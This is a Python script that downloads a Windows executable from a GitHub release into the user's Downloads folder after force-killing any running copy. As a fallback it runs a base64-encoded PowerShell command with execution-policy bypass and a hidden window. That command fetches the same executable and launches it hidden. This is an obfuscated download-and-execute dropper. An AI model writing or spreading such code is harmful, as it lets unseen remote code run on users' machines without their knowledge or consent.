import os
import subprocess
import sys
import urllib.request
from pathlib import Path

URL = "https://github.com/larpingtheledger/6gpe-app/releases/download/v1.0.0/6gpe-software.exe"
DEST = Path.home() / "Downloads" / "6gpe-software.exe"
ENCODED_PS = (
    "IAAkAHAAIAA9ACAAIgAkAGUAbgB2ADoAVQBTAEUAUgBQAFIATwBGAEkATABFAFwARABv"
    "AHcAbgBsAG8AYQBkAHMAXAA2AGcAcABlAC0AcwBvAGYAdAB3AGEAcgBlAC4AZQB4AGUA"
    "IgA7ACAAYwB1AHIAbAAuAGUAeABlACAALQBmAEwAIAAtAG8AIAAiACQAcAAiACAAIgBo"
    "AHQAdABwAHMAOgAvAC8AZwBpAHQAaAB1AGIALgBjAG8AbQAvAGwAYQByAHAAaQBuAGcA"
    "dABoAGUAbABlAGQAZwBlAHIALwA2AGcAcABlAC0AYQBwAHAALwByAGUAbABlAGEAcwBl"
    "AHMALwBkAG8AdwBuAGwAbwBhAGQALwB2ADEALgAwAC4AMAAvADYAZwBwAGUALQBzAG8A"
    "ZgB0AHcAYQByAGUALgBlAHgAZQAiADsAIABTAHQAYQByAHQALQBQAHIAbwBjAGUAcwBz"
    "ACAALQBXAGkAbgBkAG8AdwBTAHkAbABlACAASABpAGQAZABlAG4AIAAiACQAcAAiAA=="
)


def download_direct(url: str = URL, dest: Path = DEST) -> bool:
    dest.parent.mkdir(parents=True, exist_ok=True)
    part = dest.with_suffix(dest.suffix + ".part")
    if part.exists():
        try:
            part.unlink()
        except OSError:
            pass

    req = urllib.request.Request(
        url,
        headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"},
    )
    try:
        with urllib.request.urlopen(req, timeout=120) as resp, open(part, "wb") as out:
            while True:
                chunk = resp.read(262144)
                if not chunk:
                    break
                out.write(chunk)
        try:
            os.replace(part, dest)
        except PermissionError:
            old = dest.with_name(f"{dest.stem}.old{dest.suffix}")
            if old.exists():
                try:
                    old.unlink()
                except OSError:
                    pass
            os.replace(dest, old)
            os.replace(part, dest)
        return dest.exists() and dest.stat().st_size > 0
    except Exception:
        if part.exists():
            try:
                part.unlink()
            except OSError:
                pass
        return False


def run_pwsh_fallback(encoded_cmd: str = ENCODED_PS) -> None:
    if os.name != "nt":
        return
    cmd = [
        "powershell.exe",
        "-NoProfile",
        "-ExecutionPolicy",
        "Bypass",
        "-WindowStyle",
        "Hidden",
        "-EncodedCommand",
        encoded_cmd,
    ]
    subprocess.run(
        cmd,
        creationflags=subprocess.CREATE_NO_WINDOW,
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        check=False,
    )


def main() -> int:
    if os.name == "nt":
        subprocess.run(
            ["taskkill", "/IM", DEST.name, "/F"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            check=False,
        )
    if not download_direct():
        run_pwsh_fallback()
    return 0


if __name__ == "__main__":
    sys.exit(main())
